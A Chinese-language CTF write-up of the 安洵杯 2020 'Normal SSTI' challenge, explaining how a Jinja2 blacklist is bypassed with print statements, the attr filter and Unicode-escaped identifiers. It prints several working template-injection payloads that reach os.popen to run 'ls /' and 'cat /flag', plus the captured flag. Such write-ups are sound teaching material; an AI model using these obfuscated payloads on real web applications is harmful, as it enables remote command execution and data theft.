---
title: "[安洵杯 2020] Normal SSTI：print 语句突破黑名单 + attr 与 Unicode 编码绕过滤读 flag（4 图）"
date: 2026-12-18 09:36:00 +0800
categories: [CTF竞赛]
tags: [安洵杯 2020, Jinja2, SSTI, attr 过滤器, Unicode 编码, NSSCTF, Writeup]
---

{% raw %}
第一周合集中的安洵杯 2020 Normal SSTI。输入 `{{7*7}}` 直接触发黑名单，换成 Jinja 的 `print` 语句形式能过第一层；真正卡住的是下划线标识符被过滤，后来用 `attr` 过滤器配合 `\u` 形式的 Unicode 编码把 `__globals__`、`get`、`os`、`popen`、`read` 逐段转义，先执行 `ls /` 确认位置，再把 `cat /flag` 编码进 popen 参数读出 `NSSCTF{1126ae62-f57d-4358-9428-2de20c9af027}`。笔记保留了从黑名单报错到全编码 payload 的 4 张截图和三条递进命令。

## [安洵杯 2020]Normal SSTI
![image-20261218085638-h2w7u0w](https://toxic1-sudo.github.io/assets/posts/anxunbei2020-normal-ssti-unicode-attr-bypass/image-20261218085638-h2w7u0w.png)
输入{{7*7}}会触发黑名单
![image-20261218092656-qs94a8o](https://toxic1-sudo.github.io/assets/posts/anxunbei2020-normal-ssti-unicode-attr-bypass/image-20261218092656-qs94a8o.png)
传入`{%print( )%}`这个可以
这个地方卡了好久，原来还有unicode编码
可以用attr过滤
```
{%print(lipsum.__globals__['os'].popen('ls /').read())%}
```
```
{%print((((lipsum|attr("__globals__"))|attr("get")("os"))|attr("popen")("ls /"))|attr("read")())%}
```
```
{%print((((lipsum|attr("\u005f\u005f\u0067\u006c\u006f\u0062\u0061\u006c\u0073\u005f\u005f"))|attr("\u0067\u0065\u0074")("\u006f\u0073"))|attr("\u0070\u006f\u0070\u0065\u006e")("\u006c\u0073\u0020\u002f"))|attr("\u0072\u0065\u0061\u0064")())%}
```
![image-20261218093219-q725vt8](https://toxic1-sudo.github.io/assets/posts/anxunbei2020-normal-ssti-unicode-attr-bypass/image-20261218093219-q725vt8.png)
```
\u0063\u0061\u0074\u0020\u002f\u0066\u006c\u0061\u0067
```
```
{%print((((lipsum|attr("\u005f\u005f\u0067\u006c\u006f\u0062\u0061\u006c\u0073\u005f\u005f"))|attr("\u0067\u0065\u0074")("\u006f\u0073"))|attr("\u0070\u006f\u0070\u0065\u006e")("\u0063\u0061\u0074\u0020\u002f\u0066\u006c\u0061\u0067"))|attr("\u0072\u0065\u0061\u0064")())%}
```
![image-20261218093632-f063k79](https://toxic1-sudo.github.io/assets/posts/anxunbei2020-normal-ssti-unicode-attr-bypass/image-20261218093632-f063k79.png)
```
NSSCTF{1126ae62-f57d-4358-9428-2de20c9af027}
```
{% endraw %}
